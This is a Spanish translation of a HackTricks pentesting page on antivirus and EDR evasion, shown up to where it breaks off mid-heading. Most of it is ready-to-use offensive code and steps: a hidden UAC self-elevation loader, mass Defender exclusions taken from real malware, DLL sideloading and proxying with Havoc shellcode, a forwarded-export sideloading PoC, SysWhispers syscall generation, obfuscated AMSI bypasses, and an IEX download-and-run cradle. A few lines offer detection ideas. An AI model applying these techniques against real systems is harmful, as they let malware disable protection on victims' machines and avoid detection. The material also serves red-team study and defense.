# <span class="translation-source-anchor" id="antivirus-av-bypass"></span>Evasión de antivirus (AV)

{{#include ../banners/hacktricks-training.md}}

**Esta página fue escrita inicialmente por** [**@m2rc_p**](https://twitter.com/m2rc_p)!

## <span class="translation-source-anchor" id="stop-defender"></span>Detener Defender

- [defendnot](https://github.com/es3n1n/defendnot): una herramienta para impedir que Windows Defender funcione.
- [no-defender](https://github.com/es3n1n/no-defender): una herramienta para impedir que Windows Defender funcione simulando otro antivirus.
- [Desactivar Defender si tienes permisos de administrador](basic-powershell-for-pentesters/README.md)

### <span class="translation-source-anchor" id="installer-style-uac-bait-before-tampering-with-defender"></span>Engaño con UAC al estilo de un instalador antes de manipular Defender

Los cargadores públicos que se hacen pasar por trucos para juegos suelen distribuirse como instaladores sin firmar de Node.js/Nexe que primero **piden al usuario que eleve los privilegios** y solo entonces neutralizan Defender. El proceso es sencillo:

1. Comprobar si se está ejecutando con permisos administrativos mediante `net session`. El comando solo se ejecuta correctamente cuando quien lo invoca tiene permisos de administrador, por lo que un fallo indica que el cargador se está ejecutando como usuario estándar.
2. Volver a iniciarse de inmediato con el verbo `RunAs` para activar el aviso de consentimiento de UAC esperado y conservar la línea de comandos original.

```powershell
if (-not (net session 2>$null)) {
    powershell -WindowStyle Hidden -Command "Start-Process cmd.exe -Verb RunAs -WindowStyle Hidden -ArgumentList '/c ""`<path_to_loader`>""'"
    exit
}
```

Las víctimas ya creen que están instalando software «crackeado», así que normalmente aceptan el aviso, lo que le da al malware los permisos necesarios para cambiar la política de Defender.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="blanket-mppreference-exclusions-for-every-drive-letter"></span>Exclusiones generalizadas de `MpPreference` para cada letra de unidad

Una vez que obtiene permisos elevados, las cadenas del tipo GachiLoader maximizan los puntos ciegos de Defender en lugar de desactivar el servicio por completo. Primero, el cargador termina el proceso de supervisión de la interfaz gráfica (`taskkill /F /IM SecHealthUI.exe`) y luego aplica **exclusiones extremadamente amplias** para que no se puedan analizar todos los perfiles de usuario, los directorios del sistema y los discos extraíbles:

```powershell
$targets = @('C:\Users\', 'C:\ProgramData\', 'C:\Windows\')
Get-PSDrive -PSProvider FileSystem | ForEach-Object { $targets += $_.Root }
$targets | Sort-Object -Unique | ForEach-Object { Add-MpPreference -ExclusionPath $_ }
Add-MpPreference -ExclusionExtension '.sys'
```

Observaciones clave:

- El bucle recorre todos los sistemas de archivos montados (D:\, E:\, memorias USB, etc.) para que **se ignore cualquier carga útil futura que se guarde en cualquier lugar del disco**.
- La exclusión de la extensión `.sys` es previsora: los atacantes se reservan la opción de cargar controladores sin firmar más adelante sin tener que volver a modificar Defender.
- Todos los cambios se guardan en `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions`, lo que permite que las etapas posteriores confirmen que las exclusiones persisten o las amplíen sin volver a activar UAC.

Como no se detiene ningún servicio de Defender, las comprobaciones de estado más simples siguen indicando que «el antivirus está activo», aunque la inspección en tiempo real nunca analiza esas rutas.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="av-evasion-methodology"></span>**Metodología de evasión de antivirus**

Actualmente, los antivirus utilizan distintos métodos para determinar si un archivo es malicioso: detección estática, análisis dinámico y, en el caso de los EDR más avanzados, análisis del comportamiento.

### <span class="translation-source-anchor" id="static-detection"></span>**Detección estática**

La detección estática se realiza identificando cadenas maliciosas conocidas o secuencias de bytes en un binario o script, y también extrayendo información del propio archivo (por ejemplo, descripción del archivo, nombre de la empresa, firmas digitales, icono, suma de comprobación, etc.). Esto significa que el uso de herramientas públicas conocidas puede hacer que te detecten más fácilmente, ya que probablemente se hayan analizado y marcado como maliciosas. Hay varias formas de eludir este tipo de detección:

- **Cifrado**

Si cifras el binario, los antivirus no podrán detectar tu programa, pero necesitarás algún tipo de cargador para descifrarlo y ejecutar el programa en memoria.

- **Ofuscación**

A veces, basta con cambiar algunas cadenas del binario o del script para que el antivirus no lo detecte, pero esto puede llevar mucho tiempo, según lo que intentes ofuscar.

- **Herramientas personalizadas**

Si desarrollas tus propias herramientas, no habrá firmas maliciosas conocidas, pero esto requiere mucho tiempo y esfuerzo.

> [!TIP]
> Una buena herramienta para comprobar la detección estática de Windows Defender es [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck). Básicamente, divide el archivo en varios segmentos y luego pide a Defender que analice cada uno por separado; así puede indicarte exactamente qué cadenas o bytes del binario se han marcado.

Te recomiendo encarecidamente que eches un vistazo a esta [lista de reproducción de YouTube](https://www.youtube.com/playlist?list=PLj05gPj8rk_pkb12mDe4PgYZ5qPxhGKGf) sobre cómo evadir antivirus en la práctica.

### <span class="translation-source-anchor" id="offline-pe-feature-tests-for-static-classifiers"></span>Pruebas sin conexión de características PE para clasificadores estáticos

Los bytes de cargas útiles empaquetadas o cifradas son solo una de las entradas de un clasificador estático. EMBER2024 extrae características PE, como importaciones, exportaciones, secciones, encabezados y datos de Authenticode.<sup>[[48]](#references)</sup> En un experimento con un cargador, añadir 141 importaciones de apariencia inocua redujo en un 93 % la puntuación de malicia de EMBER2024, mientras que las importaciones asociadas con malware la aumentaron. Este resultado corresponde a ese modelo y esas muestras; no es una forma fiable de eludir un producto antivirus/EDR concreto.<sup>[[50]](#references)</sup>

Para una prueba autorizada de un cargador, mantén constante la carga útil y la ruta de ejecución, cambia una sola variable de compilación prevista por variante y compara las puntuaciones sin conexión. Inspecciona las características PE resultantes, ya que un cambio en la compilación puede afectar a más de un grupo de características.<sup>[[49]](#references)[[50]](#references)</sup> Para mantener las importaciones previstas en la IAT, llama a las API de Win32 elegidas desde código alcanzable. Varía la selección y distribuye los puntos de llamada entre compilaciones, en lugar de crear una función fija de camuflaje que pueda convertirse en una firma. El experimento también informó de puntuaciones más bajas con firma de código válida, entradas de exportación y más funciones que amplían `.pdata`; la firma no válida tuvo poco efecto, y el efecto de `.pdata` fue pequeño.<sup>[[50]](#references)</sup>

El paquete `thrember` proporciona extracción de características y modelos de referencia. Tras instalarlo, usa `thrember.download_models("models")` con un directorio `models` ya existente y, después, ejecuta el evaluador desde su directorio principal: la función auxiliar de descarga cambia el directorio de trabajo actual. El clasificador PE puede evaluar un directorio de compilaciones sin enviarlas a un servicio de análisis:<sup>[[48]](#references)</sup>

```python
from pathlib import Path
import lightgbm as lgb
import thrember

model = lgb.Booster(model_file="models/EMBER2024_PE.model")
for sample in sorted(Path("builds").glob("*.exe")):
    print(sample, thrember.predict_sample(model, sample.read_bytes()))
```

Mantén fijas las versiones del modelo y del extractor de características durante la comparación. Una puntuación sin conexión más baja solo muestra cómo reacciona este clasificador ante el binario modificado; no demuestra que se evada el análisis del comportamiento ni la emulación, ni el modelo diferente de un proveedor.<sup>[[49]](#references)[[50]](#references)</sup> Para ver la [mutación polimórfica en cada compilación y el camuflaje del binario externo en cargas útiles virtualizadas](virtualized-payload-execution.md#camouflaging-the-outer-go-executable), consulta el modelo de ejecución por separado.

### <span class="translation-source-anchor" id="dynamic-analysis"></span>**Análisis dinámico**

El análisis dinámico consiste en que el antivirus ejecuta tu binario en un entorno aislado y busca actividad maliciosa (por ejemplo, intentar descifrar y leer las contraseñas del navegador, realizar un volcado de memoria de LSASS, etc.). Esta parte puede ser un poco más complicada, pero aquí tienes algunas cosas que puedes hacer para evadir los entornos aislados.

- **Esperar antes de la ejecución** Dependiendo de cómo esté implementado, puede ser una excelente forma de evadir el análisis dinámico del antivirus. Los antivirus disponen de muy poco tiempo para analizar archivos y no interrumpir el flujo de trabajo del usuario, por lo que las esperas prolongadas pueden entorpecer el análisis de los binarios. El problema es que muchos entornos aislados de los antivirus simplemente pueden omitir la espera, dependiendo de cómo estén implementados.
- **Comprobar los recursos de la máquina** Por lo general, los entornos aislados cuentan con muy pocos recursos (por ejemplo, < 2 GB de RAM); de lo contrario, podrían ralentizar la máquina del usuario. También puedes ser muy creativo: por ejemplo, puedes comprobar la temperatura de la CPU o incluso la velocidad de los ventiladores; no todo estará implementado en el entorno aislado.
- **Comprobaciones específicas de la máquina** Si quieres dirigirte a un usuario cuya estación de trabajo está unida al dominio «contoso.local», puedes comprobar el dominio del equipo para ver si coincide con el que especificaste. Si no coincide, puedes hacer que tu programa se cierre.

Resulta que el nombre del equipo del entorno aislado de Microsoft Defender es HAL9TH, así que puedes comprobar el nombre del equipo en tu malware antes de ejecutarlo. Si el nombre coincide con HAL9TH, significa que estás dentro del entorno aislado de Defender, así que puedes hacer que tu programa se cierre.

<figure><img src="../images/image (209).png" alt=""><figcaption><p>fuente: <a href="https://youtu.be/StSLxFbVz0M?t=1439">https://youtu.be/StSLxFbVz0M?t=1439</a></p></figcaption></figure>

Otros consejos muy útiles de [@mgeeky](https://twitter.com/mariuszbit) para enfrentarse a entornos aislados

<figure><img src="../images/image (248).png" alt=""><figcaption><p><a href="https://discord.com/servers/red-team-vx-community-1012733841229746240">Discord de Red Team VX</a> canal #malware-dev</p></figcaption></figure>

Como ya hemos dicho en esta publicación, las **herramientas públicas** acabarán **siendo detectadas**, así que deberías plantearte lo siguiente:

Por ejemplo, si quieres volcar LSASS, **¿realmente necesitas usar mimikatz**? ¿O podrías usar otro proyecto menos conocido que también vuelque LSASS?

Probablemente, la respuesta correcta sea la segunda opción. Tomando mimikatz como ejemplo, probablemente sea una de las herramientas, si no la herramienta, más detectadas por los antivirus y los EDR. Aunque el proyecto en sí es muy interesante, también es una pesadilla usarlo para evadir los antivirus, así que busca alternativas para lograr lo que intentas hacer.

> [!TIP]
> Al modificar tus cargas útiles para evadir la detección, asegúrate de **desactivar el envío automático de muestras** en Defender y, por favor, en serio, **NO LO SUBAS A VIRUSTOTAL** si tu objetivo es lograr evadir la detección a largo plazo. Si quieres comprobar si un antivirus concreto detecta tu carga útil, instálalo en una máquina virtual, intenta desactivar el envío automático de muestras y pruébala allí hasta que estés satisfecho con el resultado.

## <span class="translation-source-anchor" id="exes-vs-dlls"></span>EXE frente a DLL

Siempre que sea posible, **prioriza el uso de DLL para evadir la detección**. Según mi experiencia, los archivos DLL suelen **detectarse mucho menos** y analizarse menos, así que es un truco muy sencillo para evitar la detección en algunos casos (si tu carga útil puede ejecutarse como DLL, claro).

Como podemos ver en esta imagen, una carga útil DLL de Havoc tiene una tasa de detección de 4/26 en antiscan.me, mientras que la carga útil EXE tiene una tasa de detección de 7/26.

<figure><img src="../images/image (1130).png" alt=""><figcaption><p>Comparación en antiscan.me de una carga útil EXE normal de Havoc frente a una DLL normal de Havoc</p></figcaption></figure>

Ahora mostraremos algunos trucos que puedes usar con archivos DLL para pasar mucho más desapercibido.

## <span class="translation-source-anchor" id="dll-sideloading--proxying"></span>Carga lateral y proxy de DLL

**La carga lateral de DLL** aprovecha el orden de búsqueda de DLL que utiliza el cargador, colocando la aplicación víctima y las cargas útiles maliciosas una junto a la otra.

Puedes buscar programas vulnerables a la carga lateral de DLL con [Siofra](https://github.com/Cybereason/siofra) y el siguiente script de PowerShell:

```bash
Get-ChildItem -Path "C:\Program Files\" -Filter *.exe -Recurse -File -Name| ForEach-Object {
    $binarytoCheck = "C:\Program Files\" + $_
    C:\Users\user\Desktop\Siofra64.exe --mode file-scan --enum-dependency --dll-hijack -f $binarytoCheck
}
```

Este comando mostrará la lista de programas susceptibles al secuestro de DLL dentro de «C:\Program Files\\» y los archivos DLL que intentan cargar.

Te recomiendo encarecidamente que **explores por tu cuenta los programas vulnerables al secuestro o la carga lateral de DLL**. Esta técnica es bastante sigilosa si se ejecuta correctamente, pero si usas programas de carga lateral de DLL conocidos públicamente, podrían detectarte fácilmente.

El simple hecho de colocar una DLL maliciosa con el nombre que un programa espera cargar no hará que se cargue tu payload, ya que el programa espera que haya funciones específicas dentro de esa DLL. Para solucionar este problema, usaremos otra técnica llamada **proxy o reenvío de DLL**.

El **proxy de DLL** reenvía las llamadas que un programa realiza desde la DLL proxy (y maliciosa) a la DLL original, preservando así la funcionalidad del programa y permitiendo ejecutar tu payload.

Usaré el proyecto [SharpDLLProxy](https://github.com/Flangvik/SharpDllProxy) de [@flangvik](https://twitter.com/Flangvik/).

Estos son los pasos que seguí:

```
1. Find an application vulnerable to DLL Sideloading (siofra or using Process Hacker)
2. Generate some shellcode (I used Havoc C2)
3. (Optional) Encode your shellcode using Shikata Ga Nai (https://github.com/EgeBalci/sgn)
4. Use SharpDLLProxy to create the proxy dll (.\SharpDllProxy.exe --dll .\mimeTools.dll --payload .\demon.bin)
```

El último comando nos dará 2 archivos: una plantilla de código fuente de DLL y la DLL original con otro nombre.

<figure><img src="../images/sharpdllproxy.gif" alt=""><figcaption></figcaption></figure>

```
5. Create a new visual studio project (C++ DLL), paste the code generated by SharpDLLProxy (Under output_dllname/dllname_pragma.c) and compile. Now you should have a proxy dll which will load the shellcode you've specified and also forward any calls to the original DLL.
```

Estos son los resultados:

<figure><img src="../images/dll_sideloading_demo.gif" alt=""><figcaption></figcaption></figure>

Tanto nuestro shellcode (codificado con [SGN](https://github.com/EgeBalci/sgn)) como la DLL proxy tienen una tasa de detección de 0/26 en [antiscan.me](https://antiscan.me)!. Yo diría que es todo un éxito.

<figure><img src="../images/image (193).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Te **recomiendo encarecidamente** que veas el [VOD de Twitch de S3cur3Th1sSh1t](https://www.twitch.tv/videos/1644171543) sobre la carga lateral de DLL y también el [video de ippsec](https://www.youtube.com/watch?v=3eROsG_WNpE) para aprender más sobre lo que hemos tratado con mayor profundidad.

### <span class="translation-source-anchor" id="abusing-forwarded-exports-forwardsideloading"></span>Abuso de exportaciones reenviadas (carga lateral mediante reenvío)

Los módulos PE de Windows pueden exportar funciones que en realidad son «reenviadores»: en lugar de apuntar a código, la entrada de exportación contiene una cadena ASCII con el formato `TargetDll.TargetFunc`. Cuando un llamador resuelve la exportación, el cargador de Windows:

- Carga `TargetDll` si aún no está cargada
- Resuelve `TargetFunc` desde ese módulo

Comportamientos clave que hay que entender:
- Si `TargetDll` es una KnownDLL, se proporciona desde el espacio de nombres protegido KnownDLLs (por ejemplo, ntdll, kernelbase, ole32).<sup>[[15]](#references)</sup>
- Si `TargetDll` no es una KnownDLL, se utiliza el orden de búsqueda normal de DLL, que incluye el directorio del módulo que está realizando la resolución del reenvío.

Esto permite una técnica de carga lateral indirecta: encontrar una DLL firmada que exporte una función reenviada a un módulo cuyo nombre no sea el de una KnownDLL y, luego, colocar esa DLL firmada en el mismo directorio que una DLL controlada por el atacante y cuyo nombre coincida exactamente con el del módulo de destino reenviado. Cuando se invoca la exportación reenviada, el cargador resuelve el reenvío y carga tu DLL desde el mismo directorio, ejecutando su DllMain.<sup>[[13]](#references)</sup>

Ejemplo observado en Windows 11:

```
keyiso.dll KeyIsoSetAuditingInterface -> NCRYPTPROV.SetAuditingInterface
```

`NCRYPTPROV.dll` no es una KnownDLL, por lo que se resuelve mediante el orden de búsqueda normal.

PoC (copiar y pegar):
1) Copia la DLL firmada del sistema en una carpeta con permisos de escritura.
```
copy C:\Windows\System32\keyiso.dll C:\test\
```
2) Coloca una `NCRYPTPROV.dll` maliciosa en la misma carpeta. Basta con una DllMain mínima para ejecutar código; no es necesario implementar la función reenviada para activar DllMain.
```c
// x64: x86_64-w64-mingw32-gcc -shared -o NCRYPTPROV.dll ncryptprov.c
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved){
    if (reason == DLL_PROCESS_ATTACH){
        HANDLE h = CreateFileA("C\\\\test\\\\DLLMain_64_DLL_PROCESS_ATTACH.txt", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if(h!=INVALID_HANDLE_VALUE){ const char *m = "hello"; DWORD w; WriteFile(h,m,5,&w,NULL); CloseHandle(h);}        
    }
    return TRUE;
}
```
3) Activa el forward con un LOLBin firmado:
```
rundll32.exe C:\test\keyiso.dll, KeyIsoSetAuditingInterface
```

Comportamiento observado:
- rundll32 (firmado) carga la `keyiso.dll` en paralelo (firmada)
- Al resolver `KeyIsoSetAuditingInterface`, el cargador sigue el forward a `NCRYPTPROV.SetAuditingInterface`
- A continuación, el cargador carga `NCRYPTPROV.dll` desde `C:\test` y ejecuta su `DllMain`
- Si `SetAuditingInterface` no está implementado, obtendrás un error de «API no encontrada» solo después de que `DllMain` ya se haya ejecutado

Consejos para buscar:
- Concéntrate en las exportaciones reenviadas cuyo módulo de destino no sea un KnownDLL. Los KnownDLL se enumeran en `HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs`.
- Puedes enumerar las exportaciones reenviadas con herramientas como:
```
dumpbin /exports C:\Windows\System32\keyiso.dll
# forwarders appear with a forwarder string e.g., NCRYPTPROV.SetAuditingInterface
```
- Consulta el inventario de forwarders de Windows 11 para buscar candidatos: https://hexacorn.com/d/apis_fwd.txt<sup>[[14]](#references)</sup>

Ideas de detección/defensa:
- Supervisa los LOLBins (p. ej., rundll32.exe) que carguen DLL firmadas desde rutas que no sean del sistema, seguidas de la carga de DLL que no sean KnownDLL y tengan el mismo nombre base desde ese directorio
- Alerta sobre cadenas de procesos/módulos como: `rundll32.exe` → `keyiso.dll` que no sea del sistema → `NCRYPTPROV.dll` en rutas modificables por el usuario
- Aplica políticas de integridad de código (WDAC/AppLocker) y deniega permisos de escritura y ejecución en directorios de aplicaciones

## <span class="translation-source-anchor" id="freeze"></span>[**Congelar**](https://github.com/optiv/Freeze)

`Freeze is a payload toolkit for bypassing EDRs using suspended processes, direct syscalls, and alternative execution methods`

Puedes usar Freeze para cargar y ejecutar tu shellcode de forma sigilosa.

```
Git clone the Freeze repo and build it (git clone https://github.com/optiv/Freeze.git && cd Freeze && go build Freeze.go)
1. Generate some shellcode, in this case I used Havoc C2.
2. ./Freeze -I demon.bin -encrypt -O demon.exe
3. Profit, no alerts from defender
```

<figure><img src="../images/freeze_demo_hacktricks.gif" alt=""><figcaption></figcaption></figure>

> [!TIP]
> La evasión es un juego del gato y el ratón: lo que funciona hoy puede detectarse mañana, así que nunca dependas de una sola herramienta; si es posible, prueba a encadenar varias técnicas de evasión.

## <span class="translation-source-anchor" id="directindirect-syscalls--ssn-resolution-syswhispers4"></span>Llamadas al sistema directas/indirectas y resolución de SSN (SysWhispers4)

A menudo, los EDR instalan **hooks inline en modo usuario** en los stubs de llamadas al sistema de `ntdll.dll`. Para eludir esos hooks, puedes generar stubs de llamadas al sistema **directas** o **indirectas** que carguen el **SSN** (número de servicio del sistema) correcto y pasen al modo kernel sin ejecutar el punto de entrada de la exportación interceptada.<sup>[[32]](#references)</sup>

**Opciones de invocación:**
- **Directa (integrada)**: emite una instrucción `syscall`/`sysenter`/`SVC #0` en el stub generado (sin acceder a una exportación de `ntdll`).
- **Indirecta**: salta a un gadget `syscall` existente dentro de `ntdll` para que la transición al kernel parezca originarse en `ntdll` (útil para evadir heurísticas); la opción **indirecta aleatorizada** elige un gadget de un conjunto para cada llamada.
- **Búsqueda de egg**: evita integrar en el disco la secuencia estática de opcode `0F 05`; resuelve una secuencia de llamada al sistema en tiempo de ejecución.

**Estrategias de resolución de SSN resistentes a los hooks:**
- **FreshyCalls (ordenación por VA)**: infiere los SSN ordenando los stubs de llamadas al sistema por dirección virtual, en lugar de leer los bytes de los stubs.
- **SyscallsFromDisk**: asigna un `\KnownDlls\ntdll.dll` limpio, lee los SSN de su sección `.text` y luego lo desasigna (omite todos los hooks en memoria).
- **RecycledGate**: combina la inferencia de SSN mediante ordenación por VA con la validación de opcodes cuando el stub está limpio; si tiene un hook, recurre a la inferencia por VA.
- **Punto de interrupción de hardware**: establece DR0 en la instrucción `syscall` y usa un VEH para capturar el SSN de `EAX` en tiempo de ejecución, sin analizar bytes afectados por hooks.

Ejemplo de uso de SysWhispers4:
```bash
# Indirect syscalls + hook-resistant resolution
python syswhispers.py --preset injection --method indirect --resolve recycled

# Resolve SSNs from a clean on-disk ntdll
python syswhispers.py --preset injection --method indirect --resolve from_disk --unhook-ntdll

# Hardware breakpoint SSN extraction
python syswhispers.py --functions NtAllocateVirtualMemory,NtCreateThreadEx --resolve hw_breakpoint
```

Al analizar exportaciones limpias de llamadas al sistema de `ntdll` x64 para obtener un SSN, acepta tanto `4C 8B D1 B8` (`mov r10, rcx; mov eax, imm32`) como la misma secuencia precedida por `F3 0F 1E FA` (`endbr64`). Esta última es un stub con prefijo CET: un analizador que dé por hecho que el SSN siempre está en un desplazamiento fijo no lo detectará. Si falla la inicialización de llamadas al sistema indirectas y el cargador recurre a `GetProcAddress`, las llamadas a través de esas exportaciones pueden volver a encontrarse con hooks en modo de usuario.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="alternate-syscall-exports-in-tprtdlldll"></span>Exportaciones alternativas de llamadas al sistema en `tprtdll.dll`

El proyecto informa que `tprtdll.dll` es una DLL firmada por Microsoft, presente en `C:\Windows\System32\` en Windows 11, compilación 26100 y posteriores. Tiene direcciones de código distintas de las de `ntdll.dll`, por lo que un hook que modifica únicamente un punto de entrada de llamada al sistema de `ntdll` no modifica el stub correspondiente de `tprtdll`. A diferencia de los métodos de resolución de SSN anteriores, este enfoque carga `tprtdll.dll` y llama directamente a una exportación `Nt*` o `Zw*` disponible mediante `GetProcAddress`. Comprueba que existan la DLL y las exportaciones necesarias, y usa los prototipos de función NT adecuados.<sup>[[55]](#references)</sup>

La prueba de concepto de inyección en el mismo proceso usa `tprtdll!NtAllocateVirtualMemoryEx` para asignar memoria RW, copia bytes con `memcpy` y cambia la región a RX con `tprtdll!ZwProtectVirtualMemory`, y crea un hilo con `tprtdll!RtlCreateUserThread`.<sup>[[56]](#references)</sup> La variante entre procesos necesita un identificador accesible del proceso de destino y usa `WriteProcessMemory` para copiar los datos.<sup>[[57]](#references)</sup> El inventario de exportaciones del proyecto no incluye `NtOpenProcess`, `NtWriteVirtualMemory` ni `NtCreateThreadEx`, por lo que no todas las operaciones de inyección pueden usar una exportación alternativa.<sup>[[55]](#references)</sup>

La prueba de concepto no demuestra que `RtlCreateUserThread` sea un stub de llamada al sistema directo ni que sus llamadas internas eviten los hooks de `ntdll` por el mero hecho de que la exportación se haya resuelto desde `tprtdll`.<sup>[[56]](#references)</sup> El ejemplo entre procesos también incorpora las direcciones de `WinExec` y `ExitThread` resueltas en el inyector; esas direcciones deben ser válidas en el proceso de destino para que funcione la carga útil del ejemplo.<sup>[[57]](#references)</sup>

Esto solo elude los hooks limitados a las exportaciones correspondientes de `ntdll`; no oculta las llamadas al sistema de la supervisión a nivel de kernel.<sup>[[55]](#references)</sup> Para una vía de inyección que, en cambio, evita las escrituras remotas y la creación de hilos, consulta [Secuestro de hilos en espera mediante Thread Name-Calling](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="amsi-anti-malware-scan-interface"></span>AMSI (interfaz de análisis antimalware)

AMSI se creó para impedir el «[malware sin archivos](https://en.wikipedia.org/wiki/Fileless_malware)». Al principio, los antivirus solo podían analizar **archivos en disco**, así que, si se conseguía ejecutar cargas útiles **directamente en memoria**, el antivirus no podía hacer nada para impedirlo, porque no tenía suficiente visibilidad.

La funcionalidad AMSI está integrada en estos componentes de Windows.

- Control de cuentas de usuario (UAC, elevación de EXE, COM, MSI o instalación de ActiveX)
- PowerShell (scripts, uso interactivo y evaluación dinámica de código)
- Windows Script Host (wscript.exe y cscript.exe)
- JavaScript y VBScript
- Macros de VBA de Office

Permite que las soluciones antivirus inspeccionen el comportamiento de los scripts al exponer su contenido sin cifrar ni ofuscar.

Al ejecutar `IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1')`, se generará la siguiente alerta en Windows Defender.

<figure><img src="../images/image (1135).png" alt=""><figcaption></figcaption></figure>

Observa cómo antepone `amsi:` y, a continuación, la ruta del ejecutable desde el que se ejecutó el script; en este caso, powershell.exe

No guardamos ningún archivo en el disco, pero AMSI nos detectó igualmente en memoria.

Además, a partir de **.NET 4.8**, el código C# también se ejecuta a través de AMSI. Esto incluso afecta a `Assembly.Load(byte[])` para cargar código en memoria. Por eso se recomienda usar versiones anteriores de .NET (como la 4.7.2 o anteriores) para ejecutar código en memoria si se quiere evadir AMSI.

Hay un par de formas de eludir AMSI:

- **Ofuscación**

Como AMSI funciona principalmente mediante detecciones estáticas, modificar los scripts que se intenta cargar puede ser una buena forma de evadir la detección.

Sin embargo, AMSI puede desofuscar scripts incluso si tienen varias capas, por lo que la ofuscación podría ser una mala opción, según cómo se haga. Esto hace que evadirlo no sea tan sencillo. No obstante, a veces basta con cambiar un par de nombres de variables y listo; depende de cuánto se haya marcado algo.

- **Elusión de AMSI**

Como AMSI se implementa cargando una DLL en el proceso de PowerShell (también cscript.exe, wscript.exe, etc.), es fácil manipularla incluso desde una cuenta sin privilegios. Debido a este defecto en la implementación de AMSI, los investigadores han encontrado varias formas de evadir el análisis de AMSI.

**Provocar un error**

Forzar que falle la inicialización de AMSI (amsiInitFailed) hará que no se inicie ningún análisis en el proceso actual. Originalmente, esto fue divulgado por [Matt Graeber](https://twitter.com/mattifestation) y Microsoft desarrolló una firma para impedir su uso generalizado.

```bash
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

Bastó una línea de código de PowerShell para dejar AMSI inutilizable en el proceso de PowerShell actual. Por supuesto, AMSI ya ha marcado esta línea, así que es necesario modificarla para utilizar esta técnica.

Aquí tienes una versión modificada de la elusión de AMSI que tomé de este [fragmento de código en GitHub](https://gist.github.com/r00t-3xp10it/a0c6a368769eec3d3255d4814802b5db).

```bash
Try{#Ams1 bypass technic nº 2
      $Xdatabase = 'Utils';$Homedrive = 'si'
      $ComponentDeviceId = "N`onP" + "ubl`ic" -join ''
      $DiskMgr = 'Syst+@.MÂ£nÂ£g' + 'e@+nt.Auto@' + 'Â£tion.A' -join ''
      $fdx = '@ms' + 'Â£InÂ£' + 'tF@Â£' + 'l+d' -Join '';Start-Sleep -Milliseconds 300
      $CleanUp = $DiskMgr.Replace('@','m').Replace('Â£','a').Replace('+','e')
      $Rawdata = $fdx.Replace('@','a').Replace('Â£','i').Replace('+','e')
      $SDcleanup = [Ref].Assembly.GetType(('{0}m{1}{2}' -f $CleanUp,$Homedrive,$Xdatabase))
      $Spotfix = $SDcleanup.GetField($Rawdata,"$ComponentDeviceId,Static")
      $Spotfix.SetValue($null,$true)
   }Catch{Throw $_}
```

Ten en cuenta que probablemente se marcará cuando se publique esta entrada, así que no publiques ningún código si tu plan es pasar desapercibido.

**Modificación de memoria**

Esta técnica fue descubierta inicialmente por [@RastaMouse](https://twitter.com/_RastaMouse/) e implica encontrar la dirección de la función "AmsiScanBuffer" en amsi.dll (responsable de analizar la entrada proporcionada por el usuario) y sobrescribirla con instrucciones para que devuelva el código E_INVALIDARG; así, el resultado del análisis real será 0, lo que se interpreta como un resultado limpio.

> [!TIP]
> Lee [https://rastamouse.me/memory-patching-amsi-bypass/](https://rastamouse.me/memory-patching-amsi-bypass/) para obtener una explicación más detallada.

También se usan muchas otras técnicas para eludir AMSI con PowerShell; consulta [**esta página**](basic-powershell-for-pentesters/index.html#amsi-bypass) y [**este repositorio**](https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell) para obtener más información.

### <span class="translation-source-anchor" id="powershell-scriptblock-smuggling-via-mismatched-ast-nodes"></span>Ocultación de ScriptBlock de PowerShell mediante nodos AST que no coinciden

Un `ScriptBlockAst` de PowerShell puede combinar la **extensión de origen** de un bloque analizado con el **`EndBlock` ejecutable** de otro.<sup>[[58]](#references)[[59]](#references)</sup> AMSI y el registro de bloques de script pueden recibir la extensión benigna mientras PowerShell compila las instrucciones sustituidas.<sup>[[58]](#references)</sup> A diferencia de los parches de `amsi.dll` anteriores, esto no modifica AMSI.<sup>[[58]](#references)</sup> La discrepancia se aplica al bloque de script manipulado, no a los scripts posteriores del proceso.<sup>[[58]](#references)</sup>

El siguiente ejemplo inocuo construye esa discrepancia y ejecuta el resultado. La extensión dice `Hello`; el bloque final copiado ejecuta `World` en su lugar.<sup>[[59]](#references)</sup>

```powershell
$shown = [ScriptBlock]::Create("Write-Output 'Hello'").Ast
$run = [ScriptBlock]::Create("Write-Output 'World'").Ast
$ast = [System.Management.Automation.Language.ScriptBlockAst]::new(
    $shown.Extent, $null, $null, $null, $run.EndBlock.Copy(), $null)
$sb = $ast.GetScriptBlock()
& $sb
```

Los fragmentos de PowerShell publicados construyen `$sb`, pero **no** lo ejecutan; hace falta `& $sb` para mostrar la discrepancia en este ejemplo independiente. La inicialización sin usar de `System.Net.WebClient` no forma parte del mecanismo AST.<sup>[[59]](#references)[[60]](#references)</sup> El registro de bloques de script puede guardar texto engañoso, pero el registro de módulos aún puede revelar los comandos que se ejecutan.<sup>[[58]](#references)[[60]](#references)</sup> Esto no es una evasión completa del registro. El [ejemplo independiente de resolución de módulos y cmdlets de PowerShell](basic-powershell-for-pentesters/#psmodulepath-and-cmdlet-name-collisions) tiene requisitos previos distintos.

### <span class="translation-source-anchor" id="amsi-com-scan-pointer-redirection-instead-of-amsiscanbuffer-patching"></span>Redirección del puntero de escaneo COM de AMSI en lugar de parchear `AmsiScanBuffer`

